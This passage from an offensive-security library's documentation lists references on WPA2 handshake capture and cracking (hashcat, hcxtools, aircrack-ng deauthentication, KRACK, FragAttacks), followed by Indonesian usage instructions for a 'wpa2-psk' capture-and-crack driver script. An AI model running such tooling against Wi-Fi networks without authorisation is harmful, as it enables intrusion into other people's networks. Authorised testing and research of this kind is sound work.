  "WPA-PBKDF2-PMKID+EAPOL" hash format specification (field
  layout and message-pair bitmask), legacy modes 2500 (hccapx)
  and 16800 (PMKID), capture/conversion workflow, and the
  cap2hashcat conversion tooling.
  https://hashcat.net/wiki/doku.php?id=cracking_wpawpa2
  https://hashcat.net/cap2hashcat/
- ZerBea, hcxtools and hcxdumptool documentation: hcxdumptool
  capture and PMKID solicitation flags, hcxpcapngtool conversion
  outputs, session summary fields, and message-pair semantics
  for 22000 lines.
  https://github.com/ZerBea/hcxdumptool
  https://github.com/ZerBea/hcxtools
- Aircrack-ng project documentation (aircrack-ng.org):
  airodump-ng capture, aireplay-ng deauthentication behaviour,
  aircrack-ng and airolib-ng cracking, and the bundled
  test/wpa.cap known-value capture.
- Vanhoef, M., "Key Reinstallation Attacks: Forcing Nonce
  Reuse in WPA2", ACM CCS 2017, and krackattacks.com - KRACK
  mechanism, per-cipher consequences, and the wpa_supplicant
  all-zero-key variant.
- Vanhoef, M., "Fragment and Forge: Breaking Wi-Fi Through
  Frame Aggregation and Fragmentation", USENIX Security 2021,
  and fragattacks.com - the CVE-2020-24586/24587/24588 design
  flaws and associated implementation CVEs.
- NotSoSecure, "One Rule To Rule Them All" - the distilled
  hashcat rule file referenced in the cracking section.
  Published default-key research referenced for vendor
  patterns: Kevin Devine's Thomson/SpeedTouch key recovery
  ("stkeys") and the UPC default-key research ("upc_keys").

---
*Part of Muse-Red by adip (adiprmx) — the original library at github.com/adiprmx/Muse-Red. © 2026 adip, licensed under the Muse-Red License (MRL) v1.0.*

<!-- usage:start -->


## Paket skrip — cara pakai

offensive-wpa2-psk - handshake capture, verification and crack driver.

**Prasyarat:** Python 3.9+ dan repo ini sudah di-clone. Tidak ada dependensi
eksternal; semua modul memakai stdlib. Skrip berjalan sama di Android (Termux atau
Harness), Linux, macOS dan Windows — shell dan path dipilih otomatis lewat
`mred.sysinfo`.

Berkas alat: `scripts/offensive_wpa2_psk.py`

### Langkah 1 — cek alatnya ada

```bash
python3 tools/muse-run.py wpa2-psk --help
```

Sinopsis: `usage: wpa2_psk [-h] [--iface IFACE] [--bssid BSSID] [--channel CHANNEL] [--out OUT] [--cap CAP] [--wordlist WORDLIST] [--run] [--evidence EVIDENCE]`

### Langkah 2 — jalankan dari root repo

```bash
python3 tools/muse-run.py wpa2-psk --iface 1
```

Tambahkan `--evidence ./evidence` untuk menyimpan bukti JSONL/TSV berstempel
waktu. Semua temuan yang mau masuk laporan harus lewat folder ini.

```bash
python3 tools/muse-run.py wpa2-psk --evidence ./evidence
```

### Langkah 3 — baca hasilnya

- exit code `0` = alat selesai, bukan berarti target rentan
- exit code `1` = gagal jalan (argumen salah, target tidak merespons, atau nol temuan)
- output manusia ada di stdout, bukti mesin ada di `evidence/`

### Opsi

| Opsi | Arti |
|---|---|
| `--help` | show this help message and exit |
| `--iface IFACE` | — |
| `--bssid BSSID` | — |
| `--channel CHANNEL` | — |
| `--out OUT` | — |
| `--cap CAP` | — |
| `--wordlist WORDLIST` | — |
| `--run` | — |
| `--evidence EVIDENCE` | — |

### Kalau gagal

| Gejala | Penyebab | Tindakan |
|---|---|---|
| `tidak ada script` | nama salah | `python3 tools/muse-run.py --list` |
| timeout | target lambat / filter | naikkan `--timeout`, pakai proxy |
| `ModuleNotFoundError: mred` | dijalankan bukan dari root | `cd` ke root repo |
| nol temuan | bisa jadi target aman | cek manual sebelum menyimpulkan |
<!-- usage:end -->
